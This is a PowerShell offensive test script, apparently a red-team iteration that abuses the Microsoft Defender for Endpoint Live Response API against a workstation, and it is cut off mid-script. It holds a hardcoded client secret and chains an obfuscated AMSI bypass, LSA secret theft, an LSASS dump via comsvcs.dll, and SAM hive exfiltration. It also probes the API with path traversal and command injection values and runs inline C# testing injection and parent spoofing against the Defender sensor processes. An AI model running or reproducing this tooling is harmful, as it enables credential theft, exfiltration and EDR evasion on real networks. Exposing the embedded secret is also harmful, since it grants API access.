# ============================================================================
#   STRESS TEST ITERATION 3 - DEEP CHAIN + FIXES + EXPANSION
#   Building on iter2 confirmed findings:
#     - SAM/SYSTEM/SECURITY hive export (MASSIVE SUCCESS)
#     - PPL=None context (we're unprotected SYSTEM, not PPL)
#     - All 7 persistence methods work
#     - DPAPI 7 cred files, 15 master keys, 5 vault entries
#     - Multi-command API queue works
#     - AMSI bypass blocked by static detection (FIX: deliver via B64)
#     - GetFile exfil 400 error (FIX: proper multi-command chain)
#
#   New tests:
#     T1: AMSI bypass via B64 executor (avoid static detection)
#     T2: LSA secrets + cached creds + DPAPI deep (direct registry)
#     T3: SenseIR/MsSense deep internals (pipes, config, handles, network)
#     T4: comsvcs.dll LSASS dump + alternative credential methods
#     T5: GetFile exfiltration (save hives then GetFile chain)
#     T6: Scriptless execution probing (API-level tricks)
#     T7: SenseIR handle duplication + injection attempt
#     T8: Transcript + cross-session persistence verification
#     T9: Advanced Hunting telemetry queries (what did MDE see?)
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",
    [string]$MachineId = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"  # ws4
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 3 - DEEP CHAIN + FIXES + EXPANSION" -ForegroundColor Cyan
Write-Host "  Target: ws4 ($MachineId)" -ForegroundColor Cyan
Write-Host "  Time: $startTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "[AUTH] Token acquired (expires: $($tokenResponse.expires_on))" -ForegroundColor Green

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPERS (reused from iter2)
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token)
    $curlArgs = @(
        '-sS', '-w', '%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', 'HasParameters=true',
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $outStr = "$curlOut"
    $httpCode = ""
    if ($outStr.Length -ge 3) { $httpCode = $outStr.Substring($outStr.Length - 3) }
    $ok = ($httpCode -eq "200" -or $httpCode -eq "201")
    return @{ OK = $ok; Code = $httpCode; Raw = $outStr }
}

function Execute-AndWait {
    param(
        [string]$MachineId,
        [hashtable]$CommandObj,
        [string]$Token,
        [int]$MaxWaitSec = 300
    )
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{
        Commands = @( $CommandObj )
        Comment = "iter3_$(Get-Date -Format 'HHmmss')"
    } | ConvertTo-Json -Depth 5

    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $headers -Method POST -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = $Matches[1]
            Write-Host "    Active request exists: $existingId - cancelling..." -ForegroundColor Yellow
            try {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" `
                    -Headers $headers -Method POST -Body '{}' -ErrorAction SilentlyContinue
                Start-Sleep -Seconds 10
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
                    -Headers $headers -Method POST -Body $body
            } catch {
                return @{ Status = "FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "" }
            }
        } else {
            return @{ Status = "FAILED"; Output = "Submit failed: $_ | Body: $errBody"; ActionId = "" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "FAILED"; Output = "No action ID"; ActionId = "" } }
    Write-Host "    ActionID: $actionId" -ForegroundColor Gray

    $waited = 0
    while ($waited -lt $MaxWaitSec) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq "Succeeded") {
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $headers
                    $resultText = Invoke-RestMethod -Uri $dlLink.value
                    return @{ Status = "SUCCESS"; Output = $resultText; ActionId = $actionId }
                } catch {
                    # Try to get command details even if download fails
                    $cmdDetails = ""
                    try { $cmdDetails = ($status.commands | ConvertTo-Json -Depth 3) } catch {}
                    return @{ Status = "SUCCESS_NO_DL"; Output = "Download failed: $_ | Commands: $cmdDetails"; ActionId = $actionId }
                }
            } elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = ""
                if ($status.commands) { $errInfo = ($status.commands | ConvertTo-Json -Depth 3) }
                return @{ Status = "FAILED"; Output = "Action $($status.status): $errInfo"; ActionId = $actionId }
            }
        } catch {
            Write-Host "    Poll error (${waited}s): $_" -ForegroundColor Yellow
        }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Timed out after ${MaxWaitSec}s"; ActionId = $actionId }
}

function Execute-MultiCommand {
    param(
        [string]$MachineId,
        [array]$Commands,
        [string]$Token,
        [int]$MaxWaitSec = 300
    )
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{
        Commands = $Commands
        Comment = "iter3_multi_$(Get-Date -Format 'HHmmss')"
    } | ConvertTo-Json -Depth 5

    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $headers -Method POST -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = $Matches[1]
            Write-Host "    Active request exists: $existingId - cancelling..." -ForegroundColor Yellow
            try {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" `
                    -Headers $headers -Method POST -Body '{}' -ErrorAction SilentlyContinue
                Start-Sleep -Seconds 10
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
                    -Headers $headers -Method POST -Body $body
            } catch {
                return @{ Status = "FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "" }
            }
        } else {
            return @{ Status = "FAILED"; Output = "Submit failed: $_ | Body: $errBody"; ActionId = "" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "FAILED"; Output = "No action ID"; ActionId = "" } }
    Write-Host "    ActionID: $actionId" -ForegroundColor Gray

    $waited = 0
    while ($waited -lt $MaxWaitSec) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq "Succeeded" -or $status.status -eq "Failed") {
                $cmdInfo = ""
                try { $cmdInfo = ($status.commands | ConvertTo-Json -Depth 3) } catch {}
                # Try downloading each command result
                $results = @()
                for ($i = 0; $i -lt $Commands.Count; $i++) {
                    try {
                        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$i)" -Headers $headers
                        $txt = Invoke-RestMethod -Uri $dl.value
                        $results += "CMD[$i]: $txt"
                    } catch {
                        $results += "CMD[$i]: DL_FAIL ($_)"
                    }
                }
                return @{
                    Status = $status.status
                    Output = ($results -join "`n---`n")
                    CommandInfo = $cmdInfo
                    ActionId = $actionId
                }
            }
        } catch {
            Write-Host "    Poll error (${waited}s): $_" -ForegroundColor Yellow
        }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Timed out after ${MaxWaitSec}s"; ActionId = $actionId }
}

function Run-AdvancedQuery {
    param([string]$Query, [string]$Label)
    Write-Host "  [$Label] Querying..." -ForegroundColor Gray
    $body = @{ Query = $Query } | ConvertTo-Json
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $body
        $count = 0
        if ($resp.Results) { $count = $resp.Results.Count }
        Write-Host "  [$Label] $count results" -ForegroundColor $(if ($count -gt 0) { "Yellow" } else { "Green" })
        return $resp
    } catch {
        Write-Host "  [$Label] ERROR: $_" -ForegroundColor Red
        return $null
    }
}

# Store all results
$allResults = @{}

# ========================================================================
#  PHASE 0: PRE-TEST OPSEC BASELINE
# ========================================================================
Write-Host "`n========== PHASE 0: PRE-TEST OPSEC ==========" -ForegroundColor Magenta

$deviceName = "ws4"
$preAlerts = Run-AdvancedQuery -Label "PRE_ALERTS" -Query "DeviceAlertEvents | where DeviceName has '$deviceName' | where Timestamp > ago(2h) | summarize count() by Title | order by count_ desc"
$preTelemetry = Run-AdvancedQuery -Label "PRE_TELEMETRY" -Query "DeviceEvents | where DeviceName has '$deviceName' | where Timestamp > ago(1h) | summarize count() by ActionType | order by count_ desc | take 25"

if ($preAlerts -and $preAlerts.Results) {
    Write-Host "  EXISTING ALERTS:" -ForegroundColor Yellow
    foreach ($r in $preAlerts.Results) { Write-Host "    $($r.Title) (x$($r.count_))" }
}

# ========================================================================
#  PHASE 1: UPLOAD SCRIPTS
# ========================================================================
Write-Host "`n========== PHASE 1: UPLOAD SCRIPTS ==========" -ForegroundColor Magenta

$scriptsToUpload = @(
    @{ Name = "st3_b64exec.ps1"; Path = "$scriptDir\st3_b64exec.ps1" },
    @{ Name = "iter3_amsi_b64.ps1"; Path = "$scriptDir\iter3_amsi_b64.ps1" },
    @{ Name = "iter3_lsa_secrets.ps1"; Path = "$scriptDir\iter3_lsa_secrets.ps1" },
    @{ Name = "iter3_senseir_deep.ps1"; Path = "$scriptDir\iter3_senseir_deep.ps1" },
    @{ Name = "iter3_comsvcs_dump.ps1"; Path = "$scriptDir\iter3_comsvcs_dump.ps1" },
    @{ Name = "iter3_getfile_exfil.ps1"; Path = "$scriptDir\iter3_getfile_exfil.ps1" }
)

foreach ($s in $scriptsToUpload) {
    Write-Host "  Uploading $($s.Name)..." -NoNewline
    $ul = Upload-ScriptCurl -FileName $s.Name -FilePath $s.Path -Token $token
    if ($ul.OK) {
        Write-Host " OK ($($ul.Code))" -ForegroundColor Green
    } else {
        Write-Host " FAIL ($($ul.Code))" -ForegroundColor Red
        Write-Host "    $($ul.Raw)" -ForegroundColor Gray
    }
    Start-Sleep -Seconds 8
}

# ========================================================================
#  PHASE 2: EXECUTE TESTS
# ========================================================================
Write-Host "`n========== PHASE 2: TEST EXECUTION ==========" -ForegroundColor Magenta

# --- T1: AMSI BYPASS VIA B64 EXECUTOR ---
Write-Host "`n[T1_AMSI_B64] AMSI bypass delivered via B64 executor..." -ForegroundColor Yellow
# Encode the AMSI bypass script content as B64 and deliver through st3_b64exec.ps1
$amsiScript = Get-Content "$scriptDir\iter3_amsi_b64.ps1" -Raw
$amsiB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($amsiScript))
$t1 = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $amsiB64 }
    )
}
$allResults["T1_AMSI_B64"] = $t1
Write-Host "  T1 Status: $($t1.Status)" -ForegroundColor $(if ($t1.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T1 Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t1.Output.Substring(0, [Math]::Min(500, $t1.Output.Length)))" -ForegroundColor Gray
Start-Sleep -Seconds 8

# --- T2: LSA SECRETS + CACHED CREDS ---
Write-Host "`n[T2_LSA_SECRETS] LSA secrets direct registry read..." -ForegroundColor Yellow
$t2 = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter3_lsa_secrets.ps1" }
    )
}
$allResults["T2_LSA_SECRETS"] = $t2
Write-Host "  T2 Status: $($t2.Status)" -ForegroundColor $(if ($t2.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T2 Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t2.Output.Substring(0, [Math]::Min(500, $t2.Output.Length)))" -ForegroundColor Gray
Start-Sleep -Seconds 8

# --- T3: SENSEIR DEEP INTERNALS ---
Write-Host "`n[T3_SENSEIR_DEEP] SenseIR/MsSense deep internals..." -ForegroundColor Yellow
$t3 = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter3_senseir_deep.ps1" }
    )
}
$allResults["T3_SENSEIR_DEEP"] = $t3
Write-Host "  T3 Status: $($t3.Status)" -ForegroundColor $(if ($t3.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T3 Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t3.Output.Substring(0, [Math]::Min(500, $t3.Output.Length)))" -ForegroundColor Gray
Start-Sleep -Seconds 8

# --- T4: COMSVCS DUMP + ALTERNATIVE CREDENTIAL METHODS ---
Write-Host "`n[T4_COMSVCS_DUMP] comsvcs.dll + alternative credential methods..." -ForegroundColor Yellow
# Deliver via B64 executor to avoid any static detection on comsvcs strings
$comsvcScript = Get-Content "$scriptDir\iter3_comsvcs_dump.ps1" -Raw
$comsvcB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($comsvcScript))
$t4 = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $comsvcB64 }
    )
}
$allResults["T4_COMSVCS_DUMP"] = $t4
Write-Host "  T4 Status: $($t4.Status)" -ForegroundColor $(if ($t4.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T4 Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t4.Output.Substring(0, [Math]::Min(500, $t4.Output.Length)))" -ForegroundColor Gray
Start-Sleep -Seconds 8

# --- T5: GETFILE EXFILTRATION (multi-command chain) ---
Write-Host "`n[T5_GETFILE_EXFIL] Save hives + GetFile exfiltration chain..." -ForegroundColor Yellow
# First: RunScript to save hives to Downloads
$t5a = Execute-AndWait -MachineId $MachineId -Token $token -CommandObj @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter3_getfile_exfil.ps1" }
    )
}
$allResults["T5_EXFIL_PREP"] = $t5a
Write-Host "  T5a (prep) Status: $($t5a.Status)" -ForegroundColor $(if ($t5a.Status -eq "SUCCESS") { "Green" } else { "Red" })
Write-Host "  T5a Output (first 500):" -ForegroundColor Gray
Write-Host "  $($t5a.Output.Substring(0, [Math]::Min(500, $t5a.Output.Length)))" -ForegroundColor Gray
Start-Sleep -Seconds 8

# Now GetFile for SAM hive
Write-Host "  T5b: GetFile SAM hive..." -ForegroundColor Yellow
$samPath = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\SAM_exfil.hiv"
$t5b = Execute-MultiCommand -MachineId $MachineId -Token $token -Commands @(
    @{
        type = "GetFile"
        params = @(
            @{ key = "Path"; value = $samPath }
        )
    }
)
$allResults["T5_GETFILE_SAM"] = $t5b
Write-Host "  T5b Status: $($t5b.Status)" -ForegroundColor $(if ($t5b.Status -match "Succeeded|SUCCESS") { "Green" } else { "Red" })
Write-Host "  T5b Output: $($t5b.Output.Substring(0, [Math]::Min(300, $t5b.Output.Length)))" -ForegroundColor Gray
if ($t5b.CommandInfo) { Write-Host "  T5b CmdInfo: $($t5b.CommandInfo.Substring(0, [Math]::Min(300, $t5b.CommandInfo.Length)))" -ForegroundColor Gray }
Start-Sleep -Seconds 8

# --- T6: SCRIPTLESS EXECUTION PROBING ---
Write-Host "`n[T6_SCRIPTLESS] API-level scriptless execution probing..." -ForegroundColor Yellow
# Test various API tricks without uploading a script

# T6a: Empty ScriptName
Write-Host "  T6a: Empty ScriptName..." -ForegroundColor Gray
$t6a_body = @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key = "ScriptName"; value = "" },
            @{ key = "Args"; value = "Write-Output SCRIPTLESS_TEST" }
        )
    })
    Comment = "iter3_scriptless_empty"
} | ConvertTo-Json -Depth 5
try {
    $t6a = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
        -Headers $jsonH -Method POST -Body $t6a_body
    $allResults["T6a_EMPTY"] = @{ Status = "SUBMITTED"; Output = ($t6a | ConvertTo-Json -Depth 3) }
    Write-Host "  T6a: SUBMITTED (unexpected!) - $($t6a.id)" -ForegroundColor Red
} catch {
    $errBody = ""
    try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    $allResults["T6a_EMPTY"] = @{ Status = "REJECTED"; Output = $errBody }
    Write-Host "  T6a: REJECTED - $($errBody.Substring(0, [Math]::Min(200, $errBody.Length)))" -ForegroundColor Green
}
Start-Sleep -Seconds 3

# T6b: ScriptName as PowerShell code
Write-Host "  T6b: ScriptName as PS code..." -ForegroundColor Gray
$t6b_body = @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key = "ScriptName"; value = "Write-Output SCRIPTLESS" }
        )
    })
    Comment = "iter3_scriptless_code"
} | ConvertTo-Json -Depth 5
try {
    $t6b = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
        -Headers $jsonH -Method POST -Body $t6b_body
    $allResults["T6b_CODE"] = @{ Status = "SUBMITTED"; Output = ($t6b | ConvertTo-Json -Depth 3) }
    Write-Host "  T6b: SUBMITTED! ActionID=$($t6b.id)" -ForegroundColor Red
} catch {
    $errBody = ""
    try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    $allResults["T6b_CODE"] = @{ Status = "REJECTED"; Output = $errBody }
    Write-Host "  T6b: REJECTED - $($errBody.Substring(0, [Math]::Min(200, $errBody.Length)))" -ForegroundColor Green
}
Start-Sleep -Seconds 3

# T6c: Path traversal in ScriptName
Write-Host "  T6c: Path traversal ScriptName..." -ForegroundColor Gray
$traversalNames = @(
    "..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
    "..\..\..\Windows\Temp\test.ps1",
    "C:\Windows\System32\cmd.exe",
    "%PROGRAMDATA%\test.ps1",
    "st3_b64exec.ps1;Write-Output INJECT"
)
foreach ($tn in $traversalNames) {
    $t6c_body = @{
        Commands = @(@{
            type = "RunScript"
            params = @(
                @{ key = "ScriptName"; value = $tn }
            )
        })
        Comment = "iter3_traversal"
    } | ConvertTo-Json -Depth 5
    try {
        $r = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $jsonH -Method POST -Body $t6c_body
        Write-Host "  T6c[$tn]: SUBMITTED! ID=$($r.id)" -ForegroundColor Red
        $allResults["T6c_$tn"] = @{ Status = "SUBMITTED"; Output = ($r | ConvertTo-Json -Depth 3) }
        # Cancel immediately
        try {
            Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($r.id)/cancel" `
                -Headers $jsonH -Method POST -Body '{}' -ErrorAction SilentlyContinue
        } catch {}
    } catch {
        $errBody = ""
        try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
        Write-Host "  T6c[$tn]: REJECTED" -ForegroundColor Green
        $allResults["T6c_$tn"] = @{ Status = "REJECTED"; Output = $errBody }
    }
    Start-Sleep -Seconds 2
}

# T6d: RunScript with only Args, no ScriptName key at all
Write-Host "  T6d: RunScript missing ScriptName param..." -ForegroundColor Gray
$t6d_body = @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key = "Args"; value = "Write-Output NO_SCRIPTNAME_TEST" }
        )
    })
    Comment = "iter3_no_scriptname"
} | ConvertTo-Json -Depth 5
try {
    $r = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
        -Headers $jsonH -Method POST -Body $t6d_body
    Write-Host "  T6d: SUBMITTED! ID=$($r.id)" -ForegroundColor Red
    $allResults["T6d_NO_SCRIPTNAME"] = @{ Status = "SUBMITTED"; Output = ($r | ConvertTo-Json -Depth 3) }
} catch {
    $errBody = ""
    try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    Write-Host "  T6d: REJECTED" -ForegroundColor Green
    $allResults["T6d_NO_SCRIPTNAME"] = @{ Status = "REJECTED"; Output = $errBody }
}
Start-Sleep -Seconds 3

# T6e: Unknown command types
Write-Host "  T6e: Unknown command types..." -ForegroundColor Gray
foreach ($cmdType in @("Execute", "Shell", "PowerShell", "Cmd", "Run")) {
    $t6e_body = @{
        Commands = @(@{
            type = $cmdType
            params = @(
                @{ key = "Command"; value = "whoami" }
            )
        })
        Comment = "iter3_cmdtype_$cmdType"
    } | ConvertTo-Json -Depth 5
    try {
        $r = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $jsonH -Method POST -Body $t6e_body
        Write-Host "  T6e[$cmdType]: SUBMITTED! ID=$($r.id)" -ForegroundColor Red
        $allResults["T6e_$cmdType"] = @{ Status = "SUBMITTED"; Output = ($r | ConvertTo-Json -Depth 3) }
    } catch {
        $errBody = ""
        try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
        Write-Host "  T6e[$cmdType]: REJECTED" -ForegroundColor Green
        $allResults["T6e_$cmdType"] = @{ Status = "REJECTED"; Output = $errBody }
    }
    Start-Sleep -Seconds 1
}

# T6f: PutFile to arbitrary path
Write-Host "  T6f: PutFile path injection..." -ForegroundColor Gray
$t6f_body = @{
    Commands = @(@{
        type = "PutFile"
        params = @(
            @{ key = "FileName"; value = "st3_b64exec.ps1" },
            @{ key = "Path"; value = "C:\Windows\Temp\" }
        )
    })
    Comment = "iter3_putfile_path"
} | ConvertTo-Json -Depth 5
try {
    $r = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
        -Headers $jsonH -Method POST -Body $t6f_body
    Write-Host "  T6f: SUBMITTED! ID=$($r.id)" -ForegroundColor Red
    $allResults["T6f_PUTFILE_PATH"] = @{ Status = "SUBMITTED"; Output = ($r | ConvertTo-Json -Depth 3) }
    # Wait briefly for result
    Start-Sleep -Seconds 15
    try {
        $s = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($r.id)" -Headers $jsonH
        Write-Host "  T6f result: $($s.status)" -ForegroundColor $(if ($s.status -eq "Succeeded") { "Red" } else { "Green" })
        if ($s.commands) { Write-Host "  T6f cmds: $(($s.commands | ConvertTo-Json -Depth 2).Substring(0, [Math]::Min(200, ($s.commands | ConvertTo-Json -Depth 2).Length)))" -ForegroundColor Gray }
    } catch {}
} catch {
    $errBody = ""
    try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    Write-Host "  T6f: REJECTED" -ForegroundColor Green
    $allResults["T6f_PUTFILE_PATH"] = @{ Status = "REJECTED"; Output = $errBody }
}
Start-Sleep -Seconds 5

# --- T7: SENSEIR INJECTION VIA B64 ---
Write-Host "`n[T7_INJECTION] SenseIR handle dup + self-parent injection..." -ForegroundColor Yellow
$injectCode = @'
$ErrorActionPreference = "Continue"
Write-Output "=== SENSEIR INJECTION ATTEMPT ==="
Write-Output "Self PID: $PID | User: $(whoami)"

# 1. Enumerate all handles in our own process
Write-Output "`n[OWN_HANDLES]"
try {
    $handleCode = @"
using System;
using System.Runtime.InteropServices;
public class HandleEnum {
    [DllImport("ntdll.dll")]
    public static extern int NtQuerySystemInformation(int cls, byte[] info, int len, out int retLen);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool DuplicateHandle(IntPtr src, IntPtr srcH, IntPtr tgt, out IntPtr tgtH, uint access, bool inherit, uint opts);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("ntdll.dll")]
    public static extern int NtQueryObject(IntPtr h, int cls, byte[] info, int len, out int retLen);

    public static string FindProcessHandles(int targetPid) {
        // Open SenseIR with PROCESS_DUP_HANDLE (0x40)
        IntPtr sirH = OpenProcess(0x0040, false, targetPid);
        if (sirH == IntPtr.Zero) return "OPEN_SIR_FAIL_DUP_HANDLE=" + Marshal.GetLastWin32Error();

        // Try opening with QUERY_LIMITED
        IntPtr sirQ = OpenProcess(0x1000, false, targetPid);
        string qResult = (sirQ != IntPtr.Zero) ? "QUERY_OK" : "QUERY_FAIL";
        if (sirQ != IntPtr.Zero) CloseHandle(sirQ);

        CloseHandle(sirH);
        return "DUP_HANDLE_OPEN=OK QUERY=" + qResult;
    }

    public static string TryCreateThread(int pid) {
        IntPtr h = OpenProcess(0x001FFFFF, false, pid);
        if (h == IntPtr.Zero) {
            int e = Marshal.GetLastWin32Error();
            // Try lower access
            h = OpenProcess(0x0042, false, pid); // CREATE_THREAD + DUP_HANDLE
            if (h == IntPtr.Zero) return "OPEN_FAIL_ALL=" + e + " THREAD+DUP=" + Marshal.GetLastWin32Error();
        }
        CloseHandle(h);
        return "OPEN_OK (didn't actually inject - just testing access)";
    }
}
"@
    Add-Type -TypeDefinition $handleCode -Language CSharp

    $sirPid = (Get-Process SenseIR -ErrorAction Stop).Id
    Write-Output "  SenseIR PID: $sirPid"
    Write-Output "  Handle access: $([HandleEnum]::FindProcessHandles($sirPid))"
    Write-Output "  Thread access: $([HandleEnum]::TryCreateThread($sirPid))"

    # Also try MsSense
    $msPid = (Get-Process MsSense -ErrorAction Stop).Id
    Write-Output "  MsSense PID: $msPid"
    Write-Output "  MsSense handle: $([HandleEnum]::FindProcessHandles($msPid))"
    Write-Output "  MsSense thread: $([HandleEnum]::TryCreateThread($msPid))"

} catch { Write-Output "  ERROR: $_" }

# 2. Can we spawn a process as child of SenseIR? (self-parenting)
Write-Output "`n[SELF_PARENT_TEST]"
try {
    $parentCode = @"
using System;
using System.Runtime.InteropServices;
public class ParentSpoof {
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool InitializeProcThreadAttributeList(IntPtr list, int count, int flags, ref IntPtr size);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool UpdateProcThreadAttribute(IntPtr list, uint flags, IntPtr attr, IntPtr val, IntPtr sz, IntPtr prev, IntPtr retSz);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr h);

    public static string TestParentAccess(int parentPid) {
        // We need PROCESS_CREATE_PROCESS (0x0080) on the parent
        IntPtr h = OpenProcess(0x0080, false, parentPid);
        if (h == IntPtr.Zero) return "CREATE_PROCESS_FAIL=" + Marshal.GetLastWin32Error();
        CloseHandle(h);
        return "CREATE_PROCESS_ACCESS_OK (could spoof parent!)";
    }
}
"@
    Add-Type -TypeDefinition $parentCode -Language CSharp

    $sirPid = (Get-Process SenseIR -ErrorAction Stop).Id
    Write-Output "  SenseIR parent spoof: $([ParentSpoof]::TestParentAccess($sirPid))"

    $msPid = (Get-Process MsSense -ErrorAction Stop).Id
    Write-Output "  MsSense parent spoof: $([ParentSpoof]::TestParentAccess($msPid))"

    # What about spawning under other interesting parents?
    foreach ($pName in @("services","csrss","winlogon","svchost")) {
        $p = Get-Process $pName -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($p) {
            Write-Output "  $pName parent spoof: $([ParentSpoof]::TestParentAccess($p.Id))"
        }
    }
} catch { Write-Output "  ERROR: $_" }

# 3. Process hollowing feasibility test
Write-Output "`n[HOLLOW_TEST]"
try {
    # Can we create a suspended process?
